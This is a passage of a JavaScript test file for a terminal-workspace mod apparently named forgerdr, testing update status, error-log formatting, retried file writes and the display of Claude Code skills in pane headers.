    parseUpdate(JSON.stringify({ ...UPDATE, pieces: "jq", step: 5 })),
    UPDATE,
  );
  deepStrictEqual(parseUpdate(JSON.stringify({ ...UPDATE, step: "" })), UPDATE);
});

test("every piece of install.sh and no other is named as install.sh names it, and one it does not know by its id", () => {
  const named = execFileSync(
    "bash",
    [
      "-c",
      `eval "$(sed -n '/^readonly PIECES=/p; /^name() {/,/^}/p' install.sh)"
      for piece in "\${PIECES[@]}"; do printf '%s\t%s\n' "$piece" "$(name "$piece")"; done`,
    ],
    { cwd: new URL("..", import.meta.url), encoding: "utf8" },
  )
    .trim()
    .split("\n")
    .map((line) => line.split("\t"));
  deepStrictEqual({ ...PIECE_NAME }, Object.fromEntries(named));
  for (const [piece, name] of named) strictEqual(pieceName(piece), name);
  strictEqual(pieceName("newpiece"), "newpiece");
  strictEqual(pieceName("constructor"), "constructor");
});

test("a piece left for the person's password says so as install.sh --update reports it", () => {
  const install = readFileSync(
    new URL("../install.sh", import.meta.url),
    "utf8",
  );
  strictEqual(
    install
      .match(
        /needs_password "\$piece"; then report "\$piece" missing "([^"]+)"/,
      )
      ?.at(1),
    PIECE_DETAIL.password,
  );
});

test("what the pieces went through, named, with why for the missing and the failed", () => {
  /** @param {string} piece @param {string} result @param {string} [detail] */
  const said = (piece, result, detail = "") => ({ detail, piece, result });
  deepStrictEqual(
    piecesSummary([
      said("jq", PIECE_RESULT.here),
      said("node", PIECE_RESULT.updated),
      said("ttt", PIECE_RESULT.updated),
      said("gh", PIECE_RESULT.installed),
      said("az", PIECE_RESULT.missing, PIECE_DETAIL.password),
      said("devops", PIECE_RESULT.missing, "needs Azure CLI (az)"),
      said("glab", PIECE_RESULT.failed, "brew: no bottle for glab"),
      said("azdo", PIECE_RESULT.removed, "removed on purpose"),
      said("look", PIECE_RESULT.refreshed),
      said("statusline", PIECE_RESULT.refreshed),
    ]),
    {
      failed: [{ name: "GitLab CLI (glab)", why: "brew: no bottle for glab" }],
      installed: ["GitHub CLI (gh)"],
      missing: [
        { name: "Azure CLI (az)", why: "needs your password" },
        { name: "azure-devops extension", why: "needs Azure CLI (az)" },
      ],
      password: true,
      refreshed: ["forgerdr look in herdr", "forgerdr status line"],
      removed: ["azdo plugin"],
      updated: ["Node.js + npm", "ttt (the IDE panel's editor)"],
    },
  );
  strictEqual(
    piecesSummary([
      said("devops", PIECE_RESULT.missing, "needs Azure CLI (az)"),
    ]).password,
    false,
  );
  deepStrictEqual(piecesSummary([]), {
    failed: [],
    installed: [],
    missing: [],
    password: false,
    refreshed: [],
    removed: [],
    updated: [],
  });
});

test("an update is offered, under way, failed or applied, and an apply that never ends counts as failed", () => {
  const minute = 60_000;
  strictEqual(phaseOf(null, 0), UPDATE_PHASE.none);
  strictEqual(phaseOf(UPDATE, 0), UPDATE_PHASE.available);
  strictEqual(
    phaseOf({ ...UPDATE, error: "plugin update: boom" }, 0),
    UPDATE_PHASE.failed,
  );
  strictEqual(
    phaseOf({ ...UPDATE, applying: 1000 }, 1000 + minute),
    UPDATE_PHASE.applying,
  );
  strictEqual(
    phaseOf({ ...UPDATE, applying: 1000 }, 1000 + 16 * minute),
    UPDATE_PHASE.failed,
  );
  strictEqual(
    phaseOf({ ...UPDATE, applied: "0.36.0", installed: "0.36.0" }, 0),
    UPDATE_PHASE.applied,
  );
  strictEqual(
    phaseOf({ ...UPDATE, installed: "0.36.0" }, 0),
    UPDATE_PHASE.none,
  );
  // An apply that died after the plugin went in leaves nothing to offer.
  strictEqual(
    phaseOf(
      { ...UPDATE, applying: 1000, installed: "0.36.0" },
      1000 + 16 * minute,
    ),
    UPDATE_PHASE.none,
  );
});

test("a look by hand finds a newer release, none, or no answer", () => {
  strictEqual(checkFound(true, UPDATE), CHECK.newer);
  strictEqual(checkFound(true, { ...UPDATE, applying: 1000 }), CHECK.newer);
  strictEqual(
    checkFound(true, { ...UPDATE, installed: "0.36.0" }),
    CHECK.upToDate,
  );
  strictEqual(checkFound(false, UPDATE), CHECK.failed);
  strictEqual(checkFound(true, null), CHECK.failed);
});

test("a check is due with none yet and an hour after the last", () => {
  strictEqual(checkDue(null, 0), true);
  strictEqual(checkDue(UPDATE, 1000 + 59 * 60_000), false);
  strictEqual(checkDue(UPDATE, 1000 + 61 * 60_000), true);
});

test("an error logs as one line: when, where and what", () => {
  const at = Date.UTC(2026, 11, 13, 9, 30);
  strictEqual(
    logLine(
      at,
      "changes: a diff could not be read",
      new Error("forge-changes.sh diff: exit 1"),
    ),
    "2026-12-13T09:30:00.000Z changes: a diff could not be read: forge-changes.sh diff: exit 1",
  );
  strictEqual(
    logLine(at, "the update's state.json is not in its shape", "{}"),
    "2026-12-13T09:30:00.000Z the update's state.json is not in its shape: {}",
  );
  strictEqual(
    logLine(
      at,
      "git: the graph could not be read",
      new Error("fatal: bad object\r\nHEAD\nstopped"),
    ),
    "2026-12-13T09:30:00.000Z git: the graph could not be read: fatal: bad object HEAD stopped",
  );
  strictEqual(
    logLine(at, "sidebar: the forge's indexing could not be read", {
      error: "exit 2",
      state: "error",
    }),
    `2026-12-13T09:30:00.000Z sidebar: the forge's indexing could not be read: {"error":"exit 2","state":"error"}`,
  );
  strictEqual(
    logLine(at, "ide: nothing to follow", undefined),
    "2026-12-13T09:30:00.000Z ide: nothing to follow: undefined",
  );
  const cyclic = {};
  cyclic.self = cyclic;
  strictEqual(
    logLine(at, "ide: nothing to follow", cyclic),
    "2026-12-13T09:30:00.000Z ide: nothing to follow: [object Object]",
  );
  const long = logLine(at, "update: forge-update.sh check", "x".repeat(5000));
  strictEqual(long.length, LOG.lineChars);
  ok(
    long.startsWith(
      "2026-12-13T09:30:00.000Z update: forge-update.sh check: x",
    ),
  );
  ok(long.endsWith("x…"));
});

test("a full log stays within the 1 MiB readTextFile reads, at 3 bytes a character", () => {
  ok(LOG.lines * (LOG.lineChars * 3 + 1) <= 1024 * 1024);
});

test("the log keeps its last lines, the newest last", () => {
  strictEqual(appendLine(null, "first"), "first\n");
  strictEqual(appendLine("first\n", "second"), "first\nsecond\n");
  const full = Array.from(
    { length: LOG.lines },
    (_, index) => `line ${index}\n`,
  ).join("");
  const lines = appendLine(full, "newest").split("\n");
  strictEqual(lines.pop(), "");
  strictEqual(lines.length, LOG.lines);
  strictEqual(lines.at(0), "line 1");
  strictEqual(lines.at(-1), "newest");
});

test("the mod logs its errors through bridges/log.js alone, so every one reaches its log file; vendored code aside", () => {
  const mod = new URL("../herdr/mods/forgerdr/", import.meta.url);
  const consoled = readdirSync(mod, { recursive: true }).filter(
    (name) =>
      name.endsWith(".js") &&
      name !== "bridges/log.js" &&
      !name.startsWith("vendor/") &&
      /\bconsole\./.test(readFileSync(new URL(name, mod), "utf8")),
  );
  deepStrictEqual(consoled, []);
});

// A text file two copies of the mod write: a read and a write each take a turn, and a write is refused when the file
// no longer holds the text expected.
const fakeFile = (text) => {
  const file = {
    read: async () => {
      await Promise.resolve();
      return file.text;
    },
    text,
    write: async (next, expected) => {
      await Promise.resolve();
      if (expected !== file.text) throw new Error("stale");
      file.text = next;
      return null;
    },
  };
  return file;
};

test("changes queued at once all land, one after another, however many more than the tries", async () => {
  const file = fakeFile(null);
  const inTurn = serially();
  const indexes = Array.from({ length: 10 }, (_, index) => index);
  await Promise.all(
    indexes.map((index) =>
      inTurn(() =>
        rewrite(
          file.read,
          file.write,
          (before) => appendLine(before, `line ${index}`),
          3,
        ),
      ),
    ),
  );
  strictEqual(file.text, indexes.map((index) => `line ${index}\n`).join(""));
});

test("a queued job that fails leaves the queue going", async () => {
  const inTurn = serially();
  const failed = inTurn(async () => {
    throw new Error("broken");
  });
  const next = inTurn(async () => "next");
  await failed.then(
    () => fail("the failure reached nobody"),
    (error) => strictEqual(error.message, "broken"),
  );
  strictEqual(await next, "next");
});

test("a write another copy beats is tried again and lands; one beaten every time gives the last refusal", async () => {
  const file = fakeFile("theirs\n");
  let beaten = false;
  const beatenOnce = (next, expected) => {
    if (!beaten) file.text = appendLine(file.text, "another copy");
    beaten = true;
    return file.write(next, expected);
  };
  deepStrictEqual(
    await rewrite(
      file.read,
      beatenOnce,
      (before) => appendLine(before, "mine"),
      3,
    ),
    { text: "theirs\nanother copy\nmine\n" },
  );
  strictEqual(file.text, "theirs\nanother copy\nmine\n");

  const busy = fakeFile(null);
  const beatenAlways = (next, expected) => {
    busy.text = appendLine(busy.text, "another copy");
    return busy.write(next, expected);
  };
  const given = await rewrite(
    busy.read,
    beatenAlways,
    (before) => appendLine(before, "mine"),
    2,
  );
  deepStrictEqual(Object.keys(given), ["refused"]);
  strictEqual(String(given.refused), "Error: stale");
  strictEqual(busy.text, "another copy\nanother copy\n");
});

test("a key with the primary one reads ⌘ before it on macOS and Ctrl+ on Linux and Windows", () => {
  deepStrictEqual(
    ["macos", "linux", "windows"].map((platform) => primaryKeys(platform, "↵")),
    ["⌘↵", "Ctrl+↵", "Ctrl+↵"],
  );
});

test("a terminal with no skills file shows no chip, and a broken one shows no skills", () => {
  const logged = [];
  const report = (where, error) => logged.push([where, error]);
  strictEqual(skillsOf(null, report), null);
  deepStrictEqual(skillsOf('{"skills":3}', report), []);
  deepStrictEqual(skillsOf("[]", report), []);
  deepStrictEqual(skillsOf("null", report), []);
  deepStrictEqual(logged, []);
  deepStrictEqual(skillsOf("not json", report), []);
  strictEqual(logged.length, 1);
  const [[where, error]] = logged;
  strictEqual(where, "skills: the skills file could not be read");
  ok(error instanceof SyntaxError);
});

test("a session's skills are its file's, in order, each with only its name, repo and path", () => {
  const logged = [];
  const review = {
    name: "checkout-review",
    path: "/work/acme-shop/.claude/skills/checkout-review",
    repo: "acme-shop",
  };
  const errors = {
    name: "api-errors",
    path: "/work/acme-api/.claude/skills/api-errors",
    repo: "acme-api",
  };
  deepStrictEqual(
    skillsOf(
      JSON.stringify({
        session: "s1",
        skills: [{ ...review, loaded: "Skill" }, errors],
      }),
      (where, error) => logged.push([where, error]),
    ),
    [review, errors],
  );
  deepStrictEqual(logged, []);
});

test("a skill entry missing a field or with one that is not text is dropped, the rest kept", () => {
  const kept = {
    name: "api-errors",
    path: "/work/acme-api/.claude/skills/api-errors",
    repo: "acme-api",
  };
  deepStrictEqual(
    skillsOf(
      JSON.stringify({
        session: "s1",
        skills: [
          { name: "no-repo", path: "/work/acme-api/.claude/skills/no-repo" },
          kept,
          {
            name: 7,
            path: "/work/acme-api/.claude/skills/7",
            repo: "acme-api",
          },
          { name: "no-path", repo: "acme-api" },
          { name: "number-path", path: 7, repo: "acme-api" },
          null,
        ],
      }),
      () => {},
    ),
    [kept],
  );
});

test("the skills chip counts them: 0 SKILLS, 1 SKILL, 3 SKILLS", () => {
  deepStrictEqual([0, 1, 3].map(skillsLabel), [
    "0 SKILLS",
    "1 SKILL",
    "3 SKILLS",
  ]);
});

test("the skills popup is as tall as its rows and as wide as its longest name and repo need, within its bounds", () => {
  const skill = (name, repo) => ({ name, path: `/work/${repo}/${name}`, repo });
  deepStrictEqual(skillsMenuSize([]), { height: 44, width: 240 });
  deepStrictEqual(skillsMenuSize([skill("x".repeat(60), "acme-shop")]), {
    height: 44,
    width: 480,
  });
  deepStrictEqual(
    skillsMenuSize([
      skill("lint", "acme-api"),
      skill("checkout-flow-review", "acme-shop"),
    ]),
    { height: 74, width: 259 },
  );
});

test("the skills popup shows twelve rows at most, its list scrolling past them", () => {
  const skills = Array.from({ length: 40 }, (_, index) => ({
    name: `skill-${index}`,
    path: `/work/acme-shop/.claude/skills/skill-${index}`,
    repo: "acme-shop",
  }));
  strictEqual(skillsMenuSize(skills).height, 374);
});

test("a read of a session's skills changes what is shown only when a skill, its order or the file's presence changed", () => {
  const review = {
    name: "checkout-review",
    path: "/work/acme-shop/.claude/skills/checkout-review",
    repo: "acme-shop",
  };
  const errors = {
    name: "api-errors",
    path: "/work/acme-api/.claude/skills/api-errors",
    repo: "acme-api",
  };
  strictEqual(
    sameSkills([review, errors], [{ ...review }, { ...errors }]),
    true,
  );
  strictEqual(sameSkills(null, null), true);
  strictEqual(sameSkills([], []), true);
  strictEqual(sameSkills([review, errors], [errors, review]), false);
  strictEqual(sameSkills([review], [review, errors]), false);
  strictEqual(sameSkills([review], [{ ...review, repo: "acme-web" }]), false);
  // No file (no chip) is not an empty one (0 SKILLS).
  strictEqual(sameSkills(null, []), false);
});

test("a pane header shows the skills read for its terminal only while a Claude Code session runs in it", () => {
  const skills = [
    {
      name: "checkout-review",
      path: "/work/acme-shop/.claude/skills/checkout-review",
      repo: "acme-shop",
    },
  ];
  const claude = { app: "claude-code", terminal: "t7" };
  deepStrictEqual(headerSkills(claude, "t7", skills), skills);
  // An empty list still shows the chip, 0 SKILLS; no file shows none.
  deepStrictEqual(headerSkills(claude, "t7", []), []);
  strictEqual(headerSkills(claude, "t7", null), null);
  strictEqual(headerSkills({ ...claude, app: "codex" }, "t7", skills), null);
  strictEqual(headerSkills({ ...claude, app: null }, "t7", skills), null);
  strictEqual(headerSkills({ ...claude, terminal: "t8" }, "t7", skills), null);
});

/** The environment the tests run in, without the variables named. */
const envWithout = (...names) =>
  Object.fromEntries(
    Object.entries(process.env).filter(([name]) => !names.includes(name)),
  );

test("the mod watches the folder the hook keeps the skills in when nothing moves it", () => {
  const home = mkdtempSync(join(tmpdir(), "forgerdr-home-"));
  try {
    strictEqual(
      execFileSync("bash", ["-c", ". bin/forge-lib.sh && forge_skills_dir"], {
        cwd: new URL("..", import.meta.url),
        encoding: "utf8",
        env: {
          ...envWithout("FORGE_SKILLS_DIR", "XDG_STATE_HOME"),
          HOME: home,
        },
      }),
      `${home}/${SKILLS.folder}\n`,
    );
  } finally {
    rmSync(home, { force: true, recursive: true });
  }
});

test("the file hooks/skills.sh writes for a session is the one the pane header reads", () => {
  const sandbox = mkdtempSync(join(tmpdir(), "forgerdr-skills-"));
  try {
    const skill = join(
      sandbox,
      "work/acme-shop/.claude/skills/checkout-review",
    );
    mkdirSync(skill, { recursive: true });
    writeFileSync(join(skill, "SKILL.md"), "# Checkout review\n");
    // A skill loaded by the Skill tool, as Claude Code writes it in the transcript.
    const transcript = join(sandbox, "transcript.jsonl");
    writeFileSync(
      transcript,
      `${JSON.stringify({
        invokedSkill: {
          name: "checkout-review",
          path: "projectSettings:checkout-review",
        },
        isMeta: true,
        message: {
          content: [
            {
              text: `Base directory for this skill: ${skill}\n\n# Checkout review`,
              type: "text",
            },
          ],
          role: "user",
        },
        type: "user",
        uuid: "u0",
      })}\n`,
    );
    const folder = join(sandbox, "skills");
    const printed = execFileSync("bash", ["hooks/skills.sh"], {
      cwd: new URL("..", import.meta.url),
      encoding: "utf8",
      env: {
        ...envWithout(
          "CLAUDE_CODE_ENTRYPOINT",
          "CLAUDE_PLUGIN_ROOT",
          "XDG_STATE_HOME",
        ),
        CLAUDE_CONFIG_DIR: join(sandbox, "config/.claude"),
        FORGE_SKILLS_DIR: folder,
        HC_TERMINAL_ID: "t7",
        HOME: sandbox,
      },
      input: JSON.stringify({
        hook_event_name: "Stop",
        session_id: "s1",
        transcript_path: transcript,
      }),
    });
    strictEqual(printed, "");
    deepStrictEqual(
      skillsOf(readFileSync(join(folder, "t7.json"), "utf8"), () =>
        fail("the hook wrote a file that is not JSON"),
      ),
      [{ name: "checkout-review", path: skill, repo: "acme-shop" }],
    );
  } finally {
    rmSync(sandbox, { force: true, recursive: true });
  }
});
